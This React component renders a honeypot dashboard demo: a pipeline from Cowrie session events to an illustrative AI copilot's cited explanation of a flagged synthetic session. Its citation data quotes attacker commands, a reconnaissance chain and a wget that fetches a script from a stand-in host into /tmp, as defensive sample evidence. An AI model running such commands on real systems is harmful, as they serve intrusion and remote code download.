import React, { useState } from 'react';
import { motion, useReducedMotion } from 'motion/react';
import { Bot, Check, Copy, Cpu, Database, FileSearch, GitCompare, RotateCcw, ShieldAlert } from 'lucide-react';
import { MOTION_TIMING } from './motionTokens';

const PIPELINE_STEPS = [
  {
    id: 'events',
    label: 'Recorded events',
    icon: Database,
    detail: '6 immutable Cowrie events indexed in SQLite with UTC microsecond precision (#101–#106).',
  },
  {
    id: 'rules',
    label: 'Detection rules',
    icon: FileSearch,
    detail: '3 deterministic rules matched: Auth Burst, Host Discovery, and Staged Fetch.',
  },
  {
    id: 'ml',
    label: 'ML classification',
    icon: Cpu,
    detail: 'Random Forest assigned MALICIOUS (0.91 uncalibrated tree-vote support).',
  },
  {
    id: 'history',
    label: 'Historical context',
    icon: GitCompare,
    detail: '86/100 behavioral resemblance to synthetic prior session HN-0388.',
  },
  {
    id: 'ai',
    label: 'Local AI explanation',
    icon: Bot,
    detail: 'Qwen3.5:9b on 127.0.0.1:11434 synthesizes grounded narrative with citations.',
  },
] as const;

const CITATIONS: Record<string, string> = {
  '#102': '14:32:10.510 UTC · cowrie.login.failed — 3 failed root/admin attempts before shell access.',
  '#104': '14:32:17.210 UTC · cowrie.command.input — "uname -a; id; cat /etc/issue" host discovery.',
  '#105': '14:32:21.910 UTC · cowrie.command.input — "wget http://198.51.100.77/probe.sh -O /tmp/p.sh" blocked by isolated egress.',
  'HN-0419': 'Synthetic session HN-0419 · 18s SSH interaction · 192.0.2.42 · Malicious (0.91).',
};

const PREDEFINED_RESPONSE_TEXT =
  'Session HN-0419 triggered three deterministic rules: repeated failed logins (#102), chained host discovery (#104), and an attempted external wget fetch (#105). The Random Forest classifier produced a score of 0.91 driven by external tool transfer plus discovery indicators. Uncertainty: 0.91 is an uncalibrated tree-vote score, not a probability of compromise.';

export const LocalIntelligenceSection: React.FC = () => {
  const reduced = useReducedMotion();
  const [activeFlow, setActiveFlow] = useState<number>(4);
  const [activeCite, setActiveCite] = useState<string>('#105');
  const [simState, setSimState] = useState<'complete' | 'processing'>('complete');
  const [copiedResp, setCopiedResp] = useState(false);

  const replayDemoResponse = () => {
    if (reduced) {
      setSimState('complete');
      return;
    }
    setSimState('processing');
    window.setTimeout(() => {
      setSimState('complete');
    }, 220);
  };

  const handleCopyResponse = () => {
    navigator.clipboard?.writeText(PREDEFINED_RESPONSE_TEXT).catch(() => {});
    setCopiedResp(true);
    window.setTimeout(() => setCopiedResp(false), 1600);
  };

  return (
    <div className="hn-intel-layout">
      <div className="hn-intel-flow" aria-label="Evidence-to-explanation pipeline">
        <div className="hn-flow-header">
          <span className="hn-mono">EVIDENCE PIPELINE // LOCAL-ONLY INFERENCE</span>
          <span className="hn-mono">127.0.0.1:11434</span>
        </div>
        <ol className="hn-flow-list">
          {PIPELINE_STEPS.map((step, idx) => {
            const Icon = step.icon;
            const selected = activeFlow === idx;
            return (
              <li key={step.id}>
                <button
                  type="button"
                  className={`hn-flow-step ${selected ? 'is-active' : ''}`}
                  aria-pressed={selected}
                  onClick={() => setActiveFlow(idx)}
                >
                  <span className="hn-flow-num hn-mono">0{idx + 1}</span>
                  <Icon size={16} aria-hidden="true" />
                  <div className="hn-flow-copy">
                    <strong>{step.label}</strong>
                    <span>{step.detail}</span>
                  </div>
                </button>
              </li>
            );
          })}
        </ol>
      </div>

      <div className="hn-copilot-demo" aria-label="Illustrative Honeynet Copilot conversation">
        <div className="hn-flow-header">
          <span className="hn-mono">HONEYNET COPILOT // PREDEFINED DEMO</span>
          <div style={{ display: 'inline-flex', alignItems: 'center', gap: 8 }}>
            <button type="button" className="hn-copy-mini" onClick={replayDemoResponse} title="Replay simulated Copilot response">
              <RotateCcw size={11} aria-hidden="true" />
              <span>Replay</span>
            </button>
            <button type="button" className="hn-copy-mini" onClick={handleCopyResponse}>
              {copiedResp ? <Check size={11} aria-hidden="true" /> : <Copy size={11} aria-hidden="true" />}
              <span>{copiedResp ? 'Copied' : 'Copy'}</span>
            </button>
          </div>
        </div>

        <div className="hn-copilot-thread">
          <div className="hn-msg hn-msg-user">
            <span className="hn-msg-role hn-mono">ANALYST</span>
            <p>Why was session HN-0419 flagged, and how certain is the classification?</p>
          </div>

          {simState === 'processing' ? (
            <div className="hn-msg hn-msg-assistant" role="status">
              <span className="hn-msg-role hn-mono">COPILOT · PREDEFINED DEMO</span>
              <p className="hn-mono" style={{ fontSize: 12 }}>Assembling grounded citations from synthetic session HN-0419…</p>
            </div>
          ) : (
            <motion.div
              key="copilot-complete"
              className="hn-msg hn-msg-assistant"
              initial={reduced ? false : { opacity: 0, y: 6 }}
              animate={{ opacity: 1, y: 0 }}
              transition={{ duration: reduced ? 0 : MOTION_TIMING.panelMs / 1000 }}
            >
              <span className="hn-msg-role hn-mono">COPILOT · QWEN3.5:9B (ILLUSTRATIVE)</span>
              <p>
                Session <button type="button" className="hn-inline-cite" onClick={() => setActiveCite('HN-0419')}>HN-0419</button> triggered three deterministic rules: repeated failed logins (<button type="button" className="hn-inline-cite" onClick={() => setActiveCite('#102')}>#102</button>), chained host discovery (<button type="button" className="hn-inline-cite" onClick={() => setActiveCite('#104')}>#104</button>), and an attempted external <code>wget</code> fetch (<button type="button" className="hn-inline-cite" onClick={() => setActiveCite('#105')}>#105</button>).
              </p>
              <p>
                <strong>Classification reasoning:</strong> The Random Forest classifier produced a score of <code>0.91</code> driven by external tool transfer plus discovery indicators.
              </p>
              <div className="hn-uncertainty-box">
                <ShieldAlert size={14} aria-hidden="true" />
                <span>
                  <strong>Uncertainty:</strong> 0.91 is an uncalibrated tree-vote score, not a probability of compromise. Observed IP <code>192.0.2.42</code> does not establish individual attribution, and Cowrie kept all execution isolated.
                </span>
              </div>
            </motion.div>
          )}
        </div>

        <div className="hn-cite-inspector" aria-live="polite">
          <span className="hn-mono">CITED EVIDENCE [{activeCite}]</span>
          <p>{CITATIONS[activeCite]}</p>
        </div>
      </div>
    </div>
  );
};
